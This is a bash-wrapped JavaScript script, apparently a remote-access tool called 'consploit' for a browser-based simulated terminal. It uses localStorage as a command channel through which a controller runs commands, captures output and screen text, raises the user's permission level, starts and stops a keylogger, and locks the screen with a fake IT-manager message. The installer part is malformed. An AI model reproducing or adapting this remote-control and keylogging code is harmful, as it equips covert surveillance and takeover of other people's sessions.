#!/bin/bash
if [ $userPermission != 4 ]; then
echo Permission denied!
exit
fi

echo Installing..
rm /tmp/script.js > /dev/null
touch /tmp/script.js
type /tmp/script.js
function waitForStorage(tag = "") {
    return new Promise(resolve => {
        const done = (reason, e) => {
            window.removeEventListener("storage", onEvent);
            clearTimeout(timer);
            console.log(
                `[${tag}] woke via ${reason}`,
                e ? { key: e.key, old: e.oldValue, new: e.newValue } : ""
            );
            resolve();
        };
        const onEvent = (e) => done("EVENT", e);
        const timer = setTimeout(() => done("TIMEOUT"), 5000);
        window.addEventListener("storage", onEvent);
    });
}
if (window.running) return 1;
if (localStorage.getItem("consploit@127.0.0.1") == null) return 1;
let host = `${shell.userName}@127.0.0.1`
localStorage.setItem(host, '');
console.log("set host to " + host);
localStorage.setItem("consploit@127.0.0.1", `init ${host}`);
while (true) {
    await waitForStorage();
    console.log("update localstorage is " + localStorage.getItem(host));
    if (localStorage.getItem(host) == "connect") break;
    localStorage.setItem(host, '');
}
console.log("found connect");
localStorage.setItem(host, '');
let command
let list
let text
let originalwrite = write;
let orginalnewline = newline;
let capturedWrite = '';
let fakewrite = (text) => {
    capturedWrite += text;
}
let fakenewline = () => {
    capturedWrite += "\n";
}
window.running = true;
function getDivText(selector) {
    const element = document.querySelector(selector);
    return element ? element.innerText : null;
}
let loggedkeys = '';
function recordkey(e) {
    if (e.key == "Space") {
        loggedkeys += " ";
        return;
    }
    if (e.key == "Enter") {
        loggedkeys += "\n";
        return;
    }
    if (e.key.length > 1) {
        loggedkeys += ` [${e.key}] `;
        return;
    }
    loggedkeys += e.key;
}
let activelistener = false
while (true) {
    await waitForStorage();
    if (localStorage.getItem(host).startsWith("command")) {
        list = localStorage.getItem(host).split(" ");
        list.shift();
        command = list.join(" ");
        await executeCommand(command);
        localStorage.setItem(host, '');
    }
    if (localStorage.getItem(host).startsWith("output")) {
        list = localStorage.getItem(host).split(" ");
        list.shift();
        command = list.join(" ");
        write = fakewrite;
        newline = fakenewline;
        await executeCommand(command);
        write = originalwrite;
        newline = orginalnewline;
        localStorage.setItem("consploit@127.0.0.1", `output ${capturedWrite}`);
        capturedWrite = '';
        localStorage.setItem(host, '');
    }
    if (localStorage.getItem(host) == "getscreen") {
        text = getDivText('#screen');
        localStorage.setItem("consploit@127.0.0.1", `output ${text}`);
        localStorage.setItem(host, '');
    }
    if (localStorage.getItem(host) == "elevate") {
        shell.userPermission = 4;
        localStorage.setItem(host, '');
    }
    if (localStorage.getItem(host) == "keylog-start") {
        if (activelistener) continue;
        window.addEventListener("keydown", recordkey);
        activelistener = true
        localStorage.setItem(host, '');
    }
    if (localStorage.getItem(host) == "keylog-stop") {
        window.removeEventListener("keydown", recordkey);
        activelistener = false
        localStorage.setItem("consploit@127.0.0.1", `output ${loggedkeys}`);
        loggedkeys = '';
        localStorage.setItem(host, '');
    }
    if (localStorage.getItem(host) == "block") {
        shell.inputMode = "block";
        clear();
        write("Your screen is blocked\nContact your IT Manager to be unblocked!\n");
        localStorage.setItem(host, '');
    }
    if (localStorage.getItem(host) == "unblock") {
        shell.inputMode = "command";
        localStorage.setItem(host, '');
        clear();
        prompt();
    }
    if (localStorage.getItem(host) == "disconnect") break;
}
localStorage.removeItem(host);
window.running = false;
console.log("disconneted")
EOF
js /tmp/script.js